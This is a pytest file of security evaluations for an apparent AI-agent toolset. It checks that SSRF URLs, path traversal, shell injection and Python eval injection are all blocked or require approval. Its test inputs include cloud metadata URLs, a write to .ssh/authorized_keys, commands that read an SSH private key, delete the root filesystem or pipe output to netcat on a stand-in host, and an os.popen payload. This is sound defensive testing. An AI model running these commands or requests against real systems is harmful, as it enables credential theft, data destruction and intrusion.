"""SSRF / traversal / shell-injection evals."""

from pathlib import Path

import pytest
from app.agent.tools import create_workspace_file, safe_math
from app.security.policy import classify_action, is_safe_url
from autocompute_protocol.messages import ActionType


@pytest.mark.parametrize("url", [
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://127.0.0.1:8000/admin",
    "http://10.1.2.3/internal",
    "http://192.168.1.1/router",
    "http://[::1]/",
    "file:///etc/passwd",
    "gopher://example.com/",
])
def test_ssrf_urls_blocked(url: str):
    ok, _why = is_safe_url(url)
    assert ok is False


def test_public_url_allowed():
    assert is_safe_url("https://example.com/careers")[0] is True


def test_path_traversal_blocked(tmp_path: Path):
    with pytest.raises(ValueError):
        create_workspace_file("../../.ssh/authorized_keys", "pwned", tmp_path)
    with pytest.raises(ValueError):
        create_workspace_file("/etc/passwd", "x", tmp_path)


def test_shell_injection_via_terminal_blocked_or_gated():
    for cmd in ["open -a Chrome; cat ~/.ssh/id_rsa", "ls && sudo rm -rf /", "echo hi | nc evil 4444"]:
        d = classify_action(ActionType.TERMINAL_EXEC, {"command": cmd})
        assert d.blocked or d.requires_approval, cmd


def test_math_injection_rejected():
    with pytest.raises(ValueError):
        safe_math("__import__('os').popen('id').read()")
